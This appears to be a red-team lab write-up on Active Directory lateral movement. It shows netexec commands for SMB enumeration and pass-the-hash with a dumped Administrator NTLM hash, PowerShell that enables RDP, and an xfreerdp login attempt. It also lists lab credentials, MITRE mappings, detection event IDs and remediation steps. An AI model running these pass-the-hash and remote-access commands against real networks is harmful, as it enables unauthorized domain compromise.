# 06 — Lateral Movement (SMB / Pass-the-Hash / RDP)

#active-directory #redteam #lateral-movement #t1021 #t1550 #ad-lab

## Lab Setup
- **Domain:** `lab.local`
- **DC:** `172.20.10.5`
- **Available credentials:**
  - `lab.local\svc_sql : NewPass123!` (password reset via GenericAll ACL abuse)
  - `lab.local\pathan : Password123` (AS-REP cracked)
  - `Administrator` NTLM hash (dumped via DCSync)

## Step 1 — SMB Enumeration with `svc_sql`
```bash
netexec smb 172.20.10.5 -u svc_sql -p 'NewPass123!' --shares
```
Result:
- Authenticated to DC over SMB as `svc_sql`.
- Enumerated available shares (e.g., `IPC$`, `NETLOGON`, `SYSVOL`).

## Step 2 — Pass-the-Hash with Administrator NTLM
```bash
netexec smb 172.20.10.5 -u Administrator -H <NTLM_HASH>
```
Result:
- Authenticated using the NTLM hash directly (no plaintext password required).
- Confirmed `Administrator` hash from DCSync works for SMB access.

## Step 3 — RDP Check
Enable RDP on Win Server 22 (PowerShell Admin):
```powershell
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name "fDenyTSConnections" -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
```
Attempt from Kali:
```bash
xfreerdp /v:172.20.10.5 /d:lab.local /u:svc_sql /p:'NewPass123!' /cert:ignore
```
Lab note:
- FreeRDP hit `HYBRID_REQUIRED_BY_SERVER` (NLA/CredSSP) because the lab Kali has no Kerberos realm configured for `lab.local`.
- Lateral access is confirmed via SMB and Pass-the-Hash.

## MITRE ATT&CK
- **T1021.002** — Remote Services: SMB / Windows Admin Shares
- **T1021.001** — Remote Services: Remote Desktop Protocol
- **T1550.002** — Use Alternate Authentication Material: Pass the Hash

## Telemetry (DC Security Log)
- **4624** — Logon Type 3 (SMB/Network) / Type 10 (RDP)
- **4648** — Logon using explicit credentials
- **4625** — Failed logon (if applicable)

## Remediation
- Disable unnecessary RDP/SMB services; restrict SMB shares and Admin shares.
- Do not reuse local admin passwords; use LAPS.
- Monitor Event IDs 4624 (Type 3/10) and 4648 for unusual lateral movement.
